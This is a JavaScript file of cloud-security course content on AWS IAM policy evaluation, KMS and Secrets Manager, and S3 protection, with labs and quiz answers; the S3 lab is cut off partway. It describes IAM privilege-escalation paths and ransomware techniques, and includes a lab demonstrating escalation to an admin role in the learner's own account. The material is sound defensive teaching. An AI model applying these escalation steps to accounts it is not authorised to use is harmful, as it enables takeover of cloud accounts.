// Topic content for AWS cloud security and Application security
Object.assign(window.TOPICS = window.TOPICS || {}, {
  "s-iam": {
    "bg": "In the IAM basics topic you learned users, groups, roles and policies. That is enough to build, but not enough to defend: most real AWS breaches start with a leaked credential or an over-broad role, and the attacker's next move is to find what that identity can do. As AWS customers grew from one account to hundreds, AWS added layers on top of plain identity policies: resource policies, permissions boundaries (2018), service control policies in AWS Organizations (2017) and resource control policies (2024). A cloud security engineer is expected to read any policy and say exactly why a request is allowed or denied, because that is how you both debug access and prove least privilege.",
    "explain": [
      "Every call to AWS is a **request**: a principal (who), an action (what, like `s3:GetObject`), a resource (which ARN) and a context (source IP, time, MFA status, tags, and so on). IAM decides allow or deny by collecting every policy that applies to that request and running one fixed algorithm. Learn the algorithm once and most access puzzles become easy.",
      {
        "h": "The evaluation logic, step by step"
      },
      "AWS starts from an **implicit deny**: nothing is allowed unless something allows it. Then it applies these rules:",
      {
        "ul": [
          "**An explicit Deny anywhere wins.** If any applicable policy (identity, resource, SCP, RCP, boundary, session) has a matching `\"Effect\": \"Deny\"`, the answer is deny. Nothing overrides it.",
          "**Organizations guardrails must allow.** If the account is in AWS Organizations, the service control policies (SCPs) on every level from the root down to the account must allow the action. Resource control policies (RCPs) do the same for the resource side. They never grant anything; they only set the outer limit.",
          "**Resource-based policy.** A bucket policy, KMS key policy or role trust policy can allow access. Within the same account, an allow in the resource policy for a named IAM user or role can be enough on its own.",
          "**Permissions boundary.** If the principal has a boundary, the action must be allowed by both the boundary and the identity policy. A boundary is a ceiling, not a grant.",
          "**Session policy.** If the session was created with a session policy (for example passed to `AssumeRole`), it also limits the result.",
          "**Identity-based policy.** Finally, the user's or role's own policies must allow the action."
        ]
      },
      "The short version interviewers like: effective permissions are the **intersection** of the guardrails (SCP, RCP, boundary, session policy) and the **union** of the grants (identity policy plus resource policy), with any explicit deny winning. For **cross-account** access the rule is stricter: the identity policy in the caller's account AND the resource policy in the owning account must both allow.",
      {
        "h": "Conditions: where the real control lives"
      },
      "Conditions let you allow an action only in a certain context. Common global condition keys include `aws:SourceIp`, `aws:MultiFactorAuthPresent`, `aws:PrincipalOrgID` (the caller belongs to my organization), `aws:SourceVpce` (the call came through my VPC endpoint), `aws:RequestedRegion` and `aws:PrincipalTag`. Tag-based access control (ABAC, attribute-based access control) compares principal tags with resource tags, so one policy can serve many teams. Here is an SCP that blocks use of any Region except Mumbai and Hyderabad, while letting global services work:",
      {
        "code": "{\n  \"Version\": \"2012-10-17\",\n  \"Statement\": [{\n    \"Sid\": \"DenyOutsideIndia\",\n    \"Effect\": \"Deny\",\n    \"NotAction\": [\"iam:*\", \"organizations:*\", \"sts:*\", \"support:*\", \"cloudfront:*\", \"route53:*\"],\n    \"Resource\": \"*\",\n    \"Condition\": {\n      \"StringNotEquals\": {\"aws:RequestedRegion\": [\"ap-south-1\", \"ap-south-2\"]}\n    }\n  }]\n}",
        "lang": "json"
      },
      "Notice the pattern: guardrails are written as **Deny with a condition**, because a Deny cannot be overridden by anyone in the member account, not even its administrator. SCPs do not affect the management account, and they do not affect service-linked roles.",
      {
        "h": "Permissions boundaries and safe delegation"
      },
      "Suppose developers need to create roles for their Lambda functions. If you give them `iam:CreateRole` and `iam:AttachRolePolicy` freely, they can create an admin role and assume it: that is **privilege escalation**. The fix is to allow role creation only when a specific boundary is attached, using the condition key `iam:PermissionsBoundary`. Any role they create is then capped by the boundary, whatever policy they attach. Also deny them the right to edit or remove the boundary itself.",
      {
        "h": "Privilege escalation paths attackers look for"
      },
      "Tools like Pacu and the open-source research by Rhino Security Labs list dozens of escalation paths. The common ones: `iam:PassRole` plus a service that runs code (`lambda:CreateFunction`, `ec2:RunInstances`) lets you hand a powerful role to code you control; `iam:CreatePolicyVersion` or `iam:PutUserPolicy` lets you rewrite your own permissions; `iam:UpdateAssumeRolePolicy` lets you add yourself to a role's trust policy; `sts:AssumeRole` on `*` lets you hop into any role whose trust policy is too loose. When you review a policy, look for these actions on wildcard resources first.",
      {
        "h": "Tools to analyse access"
      },
      {
        "ul": [
          "**IAM policy simulator**: tests whether a principal can perform an action, including SCP effects. Good for debugging.",
          "**IAM Access Analyzer**: finds resources shared outside your account or organization (external access), finds unused roles, keys and permissions (unused access), validates policies against best practices, and can generate a least-privilege policy from CloudTrail activity.",
          "**Last accessed information** in the IAM console shows when each service was last used by a principal, which helps you trim permissions.",
          "**CloudTrail** error codes `AccessDenied` and `UnauthorizedOperation` tell you which call failed; the error message now often names the policy type that caused the deny (for example \"with an explicit deny in a service control policy\").",
          "Open-source: PMapper (graphs who can become whom), Cloudsplaining (flags risky policies), Pacu (attacker view). In the AI era, assistants such as Amazon Q can explain a policy in plain words, but always confirm with the simulator; a model can misread a condition."
        ]
      },
      {
        "h": "Common mistakes"
      },
      {
        "ul": [
          "Wildcards: `\"Action\": \"*\"` or `\"Resource\": \"*\"` where a specific ARN would do.",
          "Trust policies that trust a whole account (`arn:aws:iam::111122223333:root`) without an `sts:ExternalId` or `aws:PrincipalOrgID` condition, which opens the confused deputy problem for third-party roles.",
          "Using `NotAction` with `Allow`: it grants everything except the listed actions, including services launched later.",
          "Long-lived access keys for humans instead of IAM Identity Center (formerly AWS SSO) with short-lived credentials.",
          "Using the root user for daily work, or leaving root without MFA. In Organizations you can now centrally manage and even remove root credentials for member accounts."
        ]
      }
    ],
    "terms": [
      [
        "Implicit deny",
        "The default result when no policy allows a request. It can be overridden by an allow."
      ],
      [
        "Explicit deny",
        "A policy statement with Effect Deny that matches the request. It always wins and cannot be overridden by any allow."
      ],
      [
        "Service control policy (SCP)",
        "An AWS Organizations policy attached to the root, an organizational unit or an account that sets the maximum permissions for IAM users and roles in those accounts. It never grants access by itself."
      ],
      [
        "Resource control policy (RCP)",
        "An AWS Organizations policy that sets the maximum permissions on resources (such as S3 buckets or KMS keys) in member accounts, whoever is calling. Introduced in 2024."
      ],
      [
        "Permissions boundary",
        "A managed policy attached to a user or role that caps what its identity policies can grant. Used to let others create roles safely."
      ],
      [
        "Session policy",
        "A policy passed when creating temporary credentials (for example with AssumeRole) that further limits that one session."
      ],
      [
        "Trust policy",
        "The resource policy on an IAM role that says which principals may assume the role."
      ],
      [
        "Condition key",
        "A named value in the request context, like aws:SourceIp or aws:PrincipalOrgID, that a policy Condition block can test."
      ],
      [
        "ABAC",
        "Attribute-based access control: granting access by comparing tags on the principal with tags on the resource, instead of listing every resource."
      ],
      [
        "Privilege escalation",
        "Using the permissions you have to gain permissions you were not meant to have, for example by passing an admin role to a Lambda function you control."
      ],
      [
        "iam:PassRole",
        "The permission to hand an IAM role to an AWS service, such as attaching a role to an EC2 instance or Lambda function. Dangerous on wildcard resources."
      ],
      [
        "Confused deputy",
        "A problem where a trusted service or third party is tricked into using its access on behalf of someone who should not have it. Prevented with ExternalId or source-account conditions."
      ],
      [
        "IAM Access Analyzer",
        "An AWS feature that finds external and unused access, validates policies and can generate least-privilege policies from activity logs."
      ],
      [
        "IAM Identity Center",
        "The AWS service (formerly AWS SSO) for giving people single sign-on access to many AWS accounts with short-lived credentials."
      ]
    ],
    "lab": {
      "title": "Debug a deny and block a privilege escalation",
      "cost": "Free",
      "steps": [
        "In your own personal account (never an employer's), sign in as an admin IAM Identity Center user or IAM user, not root.",
        "Create an IAM user `lab-dev` with no console access and attach an inline policy allowing `s3:ListAllMyBuckets` and `iam:CreateRole`, `iam:AttachRolePolicy` on `*`. Create an access key and configure it with `aws configure --profile labdev`.",
        "Run `aws sts get-caller-identity --profile labdev`, then `aws s3 ls --profile labdev` to confirm it works.",
        "Show the escalation risk: with the labdev profile, run `aws iam create-role --role-name lab-esc --assume-role-policy-document file://trust.json` where trust.json trusts your own account, then `aws iam attach-role-policy --role-name lab-esc --policy-arn arn:aws:iam::aws:policy/AdministratorAccess`. It succeeds: labdev can make itself an admin role.",
        "Delete lab-esc. Create a managed policy `lab-boundary` allowing only `s3:*` and `logs:*`. Change labdev's policy so `iam:CreateRole` is allowed only with the condition `\"StringEquals\": {\"iam:PermissionsBoundary\": \"arn:aws:iam::<account-id>:policy/lab-boundary\"}`.",
        "Retry the create-role command without `--permissions-boundary`: it should fail with AccessDenied. Retry with `--permissions-boundary` set: it succeeds, and even with AdministratorAccess attached the role can only do S3 and logs.",
        "Open IAM, Policy simulator (policysim.aws.amazon.com), select the lab-esc role and simulate `ec2:RunInstances` and `s3:ListBucket`. Note which is denied and why.",
        "Open IAM Access Analyzer, create an account-level external access analyzer (free) and look at the findings.",
        "Clean up: delete the role, the access key, the user and the policies."
      ],
      "verify": "The create-role call without the boundary returns AccessDenied, and the policy simulator shows ec2:RunInstances denied for the boundary-limited role while s3:ListBucket is allowed."
    },
    "resources": [
      {
        "t": "Policy evaluation logic (IAM User Guide)",
        "u": "https://docs.aws.amazon.com/IAM/latest/UserGuide/reference_policies_evaluation-logic.html",
        "k": "Docs",
        "free": true
      },
      {
        "t": "Service control policies (SCPs)",
        "u": "https://docs.aws.amazon.com/organizations/latest/userguide/orgs_manage_policies_scps.html",
        "k": "Docs",
        "free": true
      },
      {
        "t": "Resource control policies (RCPs)",
        "u": "https://docs.aws.amazon.com/organizations/latest/userguide/orgs_manage_policies_rcps.html",
        "k": "Docs",
        "free": true
      },
      {
        "t": "Permissions boundaries for IAM entities",
        "u": "https://docs.aws.amazon.com/IAM/latest/UserGuide/access_policies_boundaries.html",
        "k": "Docs",
        "free": true
      },
      {
        "t": "AWS global condition context keys",
        "u": "https://docs.aws.amazon.com/IAM/latest/UserGuide/reference_policies_condition-keys.html",
        "k": "Docs",
        "free": true
      },
      {
        "t": "What is IAM Access Analyzer?",
        "u": "https://docs.aws.amazon.com/IAM/latest/UserGuide/what-is-access-analyzer.html",
        "k": "Docs",
        "free": true
      },
      {
        "t": "CloudGoat: vulnerable-by-design AWS scenarios (Rhino Security Labs)",
        "u": "https://github.com/RhinoSecurityLabs/cloudgoat",
        "k": "Lab",
        "free": true
      },
      {
        "t": "flAWS 2 challenge",
        "u": "http://flaws2.cloud/",
        "k": "Lab",
        "free": true
      }
    ],
    "check": [
      {
        "q": "A role's identity policy allows s3:GetObject on a bucket, the bucket policy says nothing about the role, and an SCP on the OU allows only ec2:*. Can the role read the object?",
        "a": "No. The SCP sets the maximum permissions for the account and does not allow s3:GetObject, so the request is denied even though the identity policy allows it. SCPs never grant, but anything they do not allow is effectively blocked. The fix is to add S3 to the SCP's allowed actions or move the account."
      },
      {
        "q": "Explain the difference between a permissions boundary and an SCP.",
        "a": "Both are ceilings that never grant access. A permissions boundary is attached to one IAM user or role inside an account and is usually used to let someone create roles safely. An SCP is attached in AWS Organizations to the root, an OU or an account and limits every user and role in those accounts, including the account's own administrators (but not the management account)."
      },
      {
        "q": "Account A's role wants to read a bucket in account B. What must be in place?",
        "a": "Two allows: the identity policy on the role in account A must allow the S3 actions on account B's bucket ARN, and the bucket policy in account B must allow that role's ARN (or account A, ideally with a condition). Neither alone is enough across accounts. If the objects are encrypted with a customer managed KMS key, the key policy in B must also allow the role to decrypt."
      },
      {
        "q": "You see a developer policy with iam:PassRole on Resource \"*\" and lambda:CreateFunction. Why is that a finding?",
        "a": "It is a privilege escalation path. The developer can create a Lambda function and pass it any role in the account, including an admin role, then make the function do whatever that role allows. The fix is to restrict PassRole to specific role ARNs and add the iam:PassedToService condition."
      },
      {
        "q": "How would you remove unused permissions from 200 roles without breaking production?",
        "a": "Use IAM Access Analyzer unused access findings and last-accessed data to see which services and actions each role has actually used over a long enough window. Generate a candidate least-privilege policy from CloudTrail activity, test it in a lower environment, then roll it out gradually while watching CloudTrail for AccessDenied errors. Keep a fast rollback ready."
      }
    ]
  },
  "s-kms": {
    "bg": "Encryption protects data if storage, a backup or a snapshot ends up in the wrong hands, but encryption is only as strong as the protection of its keys. Before managed key services, teams kept keys in config files or on the same server as the data, which defeated the purpose. AWS Key Management Service (KMS) launched in 2014 so that keys live inside hardware security modules and every use of a key is controlled by policy and logged in CloudTrail. AWS Secrets Manager followed in 2018 to stop passwords and API keys being hard-coded in code. For a cloud security engineer, KMS is also an access-control layer: who can decrypt is often the last line between an attacker and your data.",
    "explain": [
      "You met symmetric and asymmetric encryption, hashing and TLS in the Cryptography topic. This topic is about how AWS manages the keys, and how you control and audit their use.",
      {
        "h": "KMS keys and envelope encryption"
      },
      "A **KMS key** (older docs say CMK, customer master key) is a logical key whose secret material never leaves the KMS hardware security modules (HSMs) unencrypted. You cannot download it. Instead you send data to KMS and ask it to encrypt or decrypt, and KMS only does this if your policies allow.",
      "KMS can directly encrypt only small payloads (up to 4 KB). For real data AWS services use **envelope encryption**: KMS generates a fresh **data key** with `GenerateDataKey`, returning it in two forms, plaintext and encrypted under the KMS key. The service encrypts your data locally with the plaintext data key (usually AES-256-GCM), throws the plaintext key away, and stores the encrypted data key next to the data. To read, it sends the encrypted data key to KMS for `Decrypt`, gets the plaintext key back and decrypts locally. The benefit: bulk data never travels to KMS, and every decrypt is an auditable KMS call.",
      {
        "h": "Types of keys"
      },
      {
        "ul": [
          "**AWS owned keys**: used by AWS across many customers; you cannot see or control them.",
          "**AWS managed keys** (aliases like `aws/s3`, `aws/ebs`): created in your account for a service; you can see them and their use in CloudTrail but cannot change their policy. Rotated automatically every year.",
          "**Customer managed keys**: you create and control them, including the key policy, rotation, enabling, disabling and scheduled deletion. Needed for cross-account sharing and fine-grained control. They have a monthly charge and per-request charges: check the current KMS pricing page.",
          "Key material can be generated by KMS, imported by you (BYOK, bring your own key), or held in a CloudHSM cluster you control (custom key store) or an external key manager (external key store). The more you hold, the more you can break."
        ]
      },
      {
        "h": "Key policies: the part people get wrong"
      },
      "Every KMS key has a **key policy**, a resource policy that is the primary access control. Unlike S3, an IAM policy alone cannot grant access to a KMS key: the key policy must allow it, either directly or by delegating to IAM. The default key policy contains a statement that allows the account root principal `kms:*`, which means \"let IAM policies in this account decide\". If you remove that statement and also lock out your admins, the key can become unmanageable, and AWS Support has to help.",
      "A good key policy separates **key administrators** (can manage but not use the key) from **key users** (can encrypt and decrypt but not change the policy). Conditions such as `kms:ViaService` limit use to a particular service, for example only when called through S3 in ap-south-1:",
      {
        "code": "{\n  \"Sid\": \"AllowUseOnlyViaS3\",\n  \"Effect\": \"Allow\",\n  \"Principal\": {\"AWS\": \"arn:aws:iam::111122223333:role/app-role\"},\n  \"Action\": [\"kms:Decrypt\", \"kms:GenerateDataKey\"],\n  \"Resource\": \"*\",\n  \"Condition\": {\n    \"StringEquals\": {\"kms:ViaService\": \"s3.ap-south-1.amazonaws.com\"}\n  }\n}",
        "lang": "json"
      },
      "**Grants** are a second mechanism: temporary, narrow permissions that services such as EBS create on your behalf. **Encryption context** is a set of non-secret key-value pairs bound to a ciphertext; you must supply the same context to decrypt, and it appears in CloudTrail, which helps you see which object a decrypt was for.",
      {
        "h": "Rotation and deletion"
      },
      "Automatic rotation for customer managed symmetric keys creates new key material on a schedule (yearly by default, and the period is now configurable); old material is kept so old ciphertext still decrypts, and the key ID does not change. Deleting a key is irreversible, so KMS forces a waiting period of 7 to 30 days. Any data encrypted only under that key becomes unreadable forever. Attackers know this: a ransomware pattern in AWS is to encrypt data with a key the attacker controls or to schedule deletion of yours. Alert on `ScheduleKeyDeletion` and `DisableKey` events.",
      {
        "h": "Secrets Manager and Parameter Store"
      },
      "A **secret** is a credential such as a database password or a third-party API key. **AWS Secrets Manager** stores secrets encrypted with KMS, controls access through IAM and resource policies, logs every `GetSecretValue` call in CloudTrail and can **rotate** secrets automatically using a Lambda function (managed rotation exists for RDS and some other services). **Systems Manager Parameter Store** SecureString parameters are a cheaper option for config and secrets without built-in rotation. The application fetches the secret at run time with its IAM role, so nothing sensitive sits in code, environment files or the container image.",
      {
        "code": "aws secretsmanager create-secret --name lab/db --secret-string '{\"user\":\"app\",\"pass\":\"S3cure!example\"}'\naws secretsmanager get-secret-value --secret-id lab/db --query SecretString --output text",
        "lang": "bash"
      },
      {
        "h": "Common mistakes and the security angle"
      },
      {
        "ul": [
          "Giving `kms:*` or `kms:Decrypt` on `*` to broad roles: decrypt rights are data-read rights.",
          "Thinking \"encrypted at rest\" means protected. If the attacker's stolen role can call Decrypt, encryption does nothing against them; it only helps against stolen disks and leaked snapshots.",
          "Sharing an encrypted snapshot or AMI cross-account without sharing the key, or sharing one encrypted with an AWS managed key, which cannot be shared.",
          "Secrets in Git, Lambda environment variables in plain text, or Terraform state files. Scan for them (covered later under secrets scanning) and rotate anything that leaks.",
          "No alerting on key deletion or disabling."
        ]
      }
    ],
    "terms": [
      [
        "KMS key",
        "A logical encryption key in AWS KMS whose secret material stays inside KMS hardware. Formerly called a customer master key (CMK)."
      ],
      [
        "HSM",
        "Hardware security module: tamper-resistant hardware that generates and stores keys and performs cryptographic operations without exposing the keys."
      ],
      [
        "Envelope encryption",
        "Encrypting data with a data key, then encrypting that data key with a master key, so bulk data never has to go to the key service."
      ],
      [
        "Data key",
        "A one-time symmetric key generated by KMS to encrypt actual data locally. Stored only in encrypted form next to the data."
      ],
      [
        "Customer managed key",
        "A KMS key you create and fully control: policy, rotation, enabling and deletion."
      ],
      [
        "AWS managed key",
        "A KMS key AWS creates in your account for a specific service (alias aws/servicename). You can view and audit it but not change its policy."
      ],
      [
        "Key policy",
        "The resource-based policy attached to every KMS key. It must allow access, directly or by delegating to IAM, for anyone to use the key."
      ],
      [
        "Grant",
        "A narrow, often temporary permission on a KMS key, usually created by an AWS service on your behalf."
      ],
      [
        "Encryption context",
        "Non-secret key-value data bound to a ciphertext. The same context must be supplied to decrypt, and it is logged in CloudTrail."
      ],
      [
        "kms:ViaService",
        "A condition key that limits KMS key use to requests made through a named AWS service."
      ],
      [
        "Key rotation",
        "Replacing key material on a schedule. In KMS the old material is kept so existing data still decrypts."
      ],
      [
        "BYOK",
        "Bring your own key: importing key material you generated into KMS instead of letting KMS generate it."
      ],
      [
        "Secret",
        "A sensitive credential such as a password, token or API key."
      ],
      [
        "AWS Secrets Manager",
        "An AWS service that stores, controls access to, audits and rotates secrets."
      ],
      [
        "Parameter Store",
        "A feature of AWS Systems Manager for storing configuration values, including SecureString values encrypted with KMS."
      ]
    ],
    "lab": {
      "title": "Envelope encryption and a rotated secret",
      "cost": "A few dollars; delete after",
      "steps": [
        "Set a budget alarm first (Billing, Budgets, create a monthly budget of USD 5 with an email alert). A customer managed key and a secret have small monthly charges: check the KMS and Secrets Manager pricing pages.",
        "Create a key: `aws kms create-key --description lab-key` and note the KeyId. Add an alias: `aws kms create-alias --alias-name alias/lab --target-key-id <KeyId>`.",
        "Read the default key policy: `aws kms get-key-policy --key-id alias/lab --policy-name default`. Find the statement that delegates to IAM.",
        "Generate a data key: `aws kms generate-data-key --key-id alias/lab --key-spec AES_256 --encryption-context project=lab`. Note it returns Plaintext and CiphertextBlob.",
        "Save the encrypted data key to a file (in Git Bash or CloudShell): `aws kms generate-data-key --key-id alias/lab --key-spec AES_256 --encryption-context project=lab --query CiphertextBlob --output text | base64 -d > dk.bin`. Decrypt it with `aws kms decrypt --ciphertext-blob fileb://dk.bin --encryption-context project=lab`. Then try without the encryption context and see it fail with InvalidCiphertextException.",
        "Create a secret: `aws secretsmanager create-secret --name lab/db --kms-key-id alias/lab --secret-string '{\"pass\":\"example\"}'`, then read it with get-secret-value.",
        "Open CloudTrail, Event history, filter by Event source kms.amazonaws.com and find your GenerateDataKey and Decrypt events, including the encryption context.",
        "Clean up: `aws secretsmanager delete-secret --secret-id lab/db --force-delete-without-recovery` and `aws kms schedule-key-deletion --key-id alias/lab --pending-window-in-days 7`."
      ],
      "verify": "Decrypt succeeds with the right encryption context and fails without it, and CloudTrail shows your Decrypt calls with the encryptionContext field filled in."
    },
    "resources": [
      {
        "t": "AWS KMS concepts",
        "u": "https://docs.aws.amazon.com/kms/latest/developerguide/concepts.html",
        "k": "Docs",
        "free": true
      },
      {
        "t": "Key policies in AWS KMS",
        "u": "https://docs.aws.amazon.com/kms/latest/developerguide/key-policies.html",
        "k": "Docs",
        "free": true
      },
      {
        "t": "Rotate AWS KMS keys",
        "u": "https://docs.aws.amazon.com/kms/latest/developerguide/rotate-keys.html",
        "k": "Docs",
        "free": true
      },
      {
        "t": "What is AWS Secrets Manager?",
        "u": "https://docs.aws.amazon.com/secretsmanager/latest/userguide/intro.html",
        "k": "Docs",
        "free": true
      },
      {
        "t": "Rotate AWS Secrets Manager secrets",
        "u": "https://docs.aws.amazon.com/secretsmanager/latest/userguide/rotating-secrets.html",
        "k": "Docs",
        "free": true
      },
      {
        "t": "AWS Systems Manager Parameter Store",
        "u": "https://docs.aws.amazon.com/systems-manager/latest/userguide/systems-manager-parameter-store.html",
        "k": "Docs",
        "free": true
      }
    ],
    "check": [
      {
        "q": "Explain envelope encryption and why AWS uses it.",
        "a": "Data is encrypted locally with a data key, and the data key is encrypted under a KMS key and stored beside the data. KMS only ever handles small keys, never the bulk data, which is faster and cheaper. Every read still needs a KMS Decrypt call, so access is policy-controlled and logged in CloudTrail."
      },
      {
        "q": "An IAM role has a policy allowing kms:Decrypt on a key, but decrypt fails with AccessDenied. What do you check?",
        "a": "First the key policy: KMS keys require the key policy to allow access, either to the role directly or by delegating to IAM with the account root statement. If the key policy has no such statement, the IAM policy does nothing. Then check for explicit denies (SCPs, key policy conditions like kms:ViaService), the encryption context, and whether the key is disabled or in another Region."
      },
      {
        "q": "Your EBS volumes are encrypted. An attacker steals credentials for a role with ec2:CreateSnapshot and kms:Decrypt. Does encryption protect you?",
        "a": "No. Encryption at rest protects against loss of physical media or leaked unencrypted copies, but this role can use the key legitimately. Protection comes from limiting who can decrypt, using conditions like kms:ViaService, separating key users from administrators, and detecting unusual KMS and snapshot activity in CloudTrail and GuardDuty."
      },
      {
        "q": "You find a database password committed to a public GitHub repository. What do you do?",
        "a": "Treat it as compromised: rotate the password immediately, then check database and CloudTrail logs for use since the commit time. Removing the commit is not enough because it may already be cloned or scanned by bots. Move the secret into Secrets Manager with rotation, have the app read it at run time with its role, and add secrets scanning to the pipeline."
      },
      {
        "q": "Why should you alert on ScheduleKeyDeletion?",
        "a": "Deleting a KMS key makes every piece of data encrypted only under it permanently unreadable, so it is a destructive, ransomware-like action. The 7 to 30 day waiting period gives you time to cancel, but only if someone notices. An EventBridge rule on that CloudTrail event, sent to the security team, is a cheap and important control."
      }
    ]
  },
  "s-s3": {
    "bg": "Amazon S3 is where most organisations keep their most sensitive bulk data: backups, logs, exports, documents and data lakes. For years, misconfigured S3 buckets were the most common cause of cloud data leaks, because a bucket could be made public with one ACL change and anyone on the internet could list and download it. AWS responded in layers: Block Public Access in 2018, default encryption of new objects in January 2023, and from April 2023 new buckets have Block Public Access on and ACLs disabled by default. Amazon Macie was added to find sensitive data such as personal information inside buckets. A cloud security engineer must be able to reason about every way a bucket can be reached and prove that sensitive data is not exposed.",
    "explain": [
      "You already know S3 basics from the Storage topic: buckets, objects, storage classes and lifecycle. Here we look at who can reach the data and how to prove it.",
      {
        "h": "The layers that decide S3 access"
      },
      "A request to S3 is evaluated using the IAM logic from the IAM deep dive, with S3-specific pieces added:",
      {
        "ul": [
          "**Block Public Access (BPA)**: four settings at the account level and bucket level that override any policy or ACL that would make data public. If BPA is on, a public bucket policy is rejected or ignored. Turn it on at the account level (and enforce it by SCP) unless a bucket truly must be public.",
          "**Bucket policy**: a resource policy on the bucket. It can allow other accounts, enforce encryption, require TLS, or restrict access to a VPC endpoint.",
          "**Identity policies** on the calling user or role.",
          "**ACLs (access control lists)**: the old per-object and per-bucket permission system. With Object Ownership set to **Bucket owner enforced**, ACLs are disabled and the bucket owner owns every object. This is now the default and recommended setting.",
          "**Access points**: named entry points to a bucket, each with its own policy, useful when many teams share one data lake. Multi-Region access points and S3 Object Lambda also exist.",
          "**KMS key policy**, if objects use SSE-KMS: the caller also needs decrypt rights."
        ]
      },
      {
        "h": "A strong bucket policy"
      },
      "This policy denies any request not using TLS and any access that does not come through the organisation's VPC endpoint, while the IAM policies grant the actual permissions:",
      {
        "code": "{\n  \"Version\": \"2012-10-17\",\n  \"Statement\": [\n    {\n      \"Sid\": \"DenyInsecureTransport\",\n      \"Effect\": \"Deny\",\n      \"Principal\": \"*\",\n      \"Action\": \"s3:*\",\n      \"Resource\": [\"arn:aws:s3:::acme-pii-data\", \"arn:aws:s3:::acme-pii-data/*\"],\n      \"Condition\": {\"Bool\": {\"aws:SecureTransport\": \"false\"}}\n    },\n    {\n      \"Sid\": \"DenyOutsideVpce\",\n      \"Effect\": \"Deny\",\n      \"Principal\": \"*\",\n      \"Action\": [\"s3:GetObject\", \"s3:PutObject\"],\n      \"Resource\": \"arn:aws:s3:::acme-pii-data/*\",\n      \"Condition\": {\"StringNotEquals\": {\"aws:SourceVpce\": \"vpce-0abc123example\"}}\n    }\n  ]\n}",
        "lang": "json"
      },
      "Be careful with deny-all conditions like the second statement: they also block your own admins from the console. Real policies often add an exception for a break-glass role using `aws:PrincipalArn`.",
      {
        "h": "Encryption options"
      },
      {
        "ul": [
          "**SSE-S3**: S3 manages the keys (AES-256). Applied by default to all new objects since January 2023.",
          "**SSE-KMS**: keys in KMS, so access also needs `kms:Decrypt`, and every use is logged. Turn on **S3 Bucket Keys** to cut the number of KMS calls and their cost.",
          "**DSSE-KMS**: dual-layer server-side encryption, for rules that require two layers.",
          "**SSE-C**: you supply the key with each request; S3 does not store it. Attackers have abused SSE-C to re-encrypt victims' objects with a key only they know, as a form of ransomware; you can block it with a bucket policy condition on `s3:x-amz-server-side-encryption-customer-algorithm`.",
          "**Client-side encryption**: you encrypt before upload."
        ]
      },
      {
        "h": "Protecting against deletion and ransomware"
      },
      "**Versioning** keeps old versions when objects are overwritten or deleted. **MFA Delete** requires MFA to permanently delete versions. **S3 Object Lock** stores objects in WORM (write once, read many) mode for a retention period; in compliance mode not even the root user can delete them early. Combine with **Replication** to a separate account for backups an attacker in the main account cannot touch.",
      {
        "h": "Finding exposure and sensitive data"
      },
      {
        "ul": [
          "**IAM Access Analyzer for S3** lists buckets shared publicly or with external accounts.",
          "**AWS Config** rules such as `s3-bucket-public-read-prohibited` and Security Hub CSPM controls check configuration continuously.",
          "**S3 server access logs** and **CloudTrail data events** record object-level reads and writes. Data events are not on by default and cost money per event, so enable them on sensitive buckets.",
          "**Amazon Macie** uses pattern matching and machine learning to discover sensitive data (names, credit card numbers, credentials, and custom identifiers you define, such as Aadhaar or PAN number formats) and reports findings. It also reports bucket-level security posture. Automated sensitive data discovery samples objects to keep cost down; full discovery jobs cost per GB scanned, so check the Macie pricing page."
        ]
      },
      {
        "h": "Common mistakes"
      },
      {
        "ul": [
          "`\"Principal\": \"*\"` with `s3:GetObject` and no condition: a public bucket.",
          "Allowing `s3:ListBucket` publicly, which lets anyone enumerate every object name.",
          "Granting access to \"Any authenticated AWS user\" through an old ACL: that means anyone with any AWS account, not your users.",
          "Static website buckets used for things that are not public.",
          "Presigned URLs with very long expiry shared in tickets or chat. A presigned URL gives anyone holding it the signer's access to that object until it expires.",
          "Bucket names that reveal data or are predictable, and dangling DNS records pointing to deleted buckets that someone else can re-create (bucket takeover)."
        ]
      },
      "Traditional tools for this work include the AWS CLI and Config; current posture tools include Security Hub CSPM, Prowler and commercial CNAPPs; AI-era tools can summarise Macie findings, but the decision to make data public should always be a human, reviewed one."
    ],
    "terms": [
      [
        "Block Public Access (BPA)",
        "Account- and bucket-level S3 settings that override any policy or ACL that would make data public."
      ],
      [
        "Bucket policy",
        "A JSON resource policy attached to an S3 bucket that allows or denies access to it and its objects."
      ],
      [
        "ACL",
        "Access control list: S3's older permission system on buckets and objects, now disabled by default."
      ],
      [
        "Object Ownership",
        "An S3 bucket setting; Bucket owner enforced disables ACLs and makes the bucket owner own all objects."
      ],
      [
        "Access point",
        "A named network endpoint for a bucket with its own policy, used to manage shared access at scale."
      ],
      [
        "SSE-S3, SSE-KMS, SSE-C",
        "Server-side encryption with S3-managed keys, with KMS keys, or with keys the customer supplies on each request."
      ],
      [
        "S3 Bucket Key",
        "A bucket-level data key that reduces the number of calls S3 makes to KMS when using SSE-KMS."
      ],
      [
        "Versioning",
        "Keeping every version of an object so overwrites and deletes can be undone."
      ],
      [
        "Object Lock",
        "S3 feature that stores objects in WORM mode so they cannot be deleted or changed for a set retention period."
      ],
      [
        "WORM",
        "Write once, read many: data that cannot be modified or deleted after writing, for a defined period."
      ],
      [
        "Presigned URL",
        "A time-limited URL signed with someone's credentials that lets anyone who has it perform one S3 operation."
      ],
      [
        "CloudTrail data events",
        "Optional, paid CloudTrail logging of object-level operations such as GetObject and PutObject."
      ],
      [
        "Amazon Macie",
        "An AWS service that discovers and reports sensitive data in S3 using pattern matching and machine learning."
      ],
      [
        "PII",
        "Personally identifiable information: data that can identify a person, such as name, phone number, Aadhaar or PAN."
      ]
    ],
    "lab": {
      "title": "Lock down a bucket and find planted sensitive data",
      "cost": "Free tier",
      "steps": [
        "Read flAWS level 1 to 3 (flaws.cloud) first: it shows public and authenticated-user bucket mistakes from the attacker's side, without touching your account.",
        "In your own account, check account-level BPA: `aws s3control get-public-access-block --account-id <id>`. If missing, enable all four settings with `put-public-access-block`.",
        "Create a bucket in ap-south-1 and check its ownership setting: `aws s3api get-bucket-ownership-controls --bucket <name>` should show BucketOwnerEnforced.",
        "Apply the DenyInsecureTransport statement from this topic as a bucket policy with `aws s3api put-bucket-policy`. Test: `aws s3 ls s3://<name> --endpoint-url http://s3.ap-south-1.amazonaws.com` should be denied, while normal HTTPS works.",
        "Enable versioning (`put-bucket-versioning --versioning-configuration Status=Enabled`), upload a file twice, delete it, then list versions with `list-object-versions` and restore it.",
        "Upload a small CSV of fake test data with obviously fake names and dummy card numbers such as 4111 1111 1111 1111. Enable Macie (it has a free trial; check the pricing page) and run a one-time sensitive data discovery job on just this bucket.",
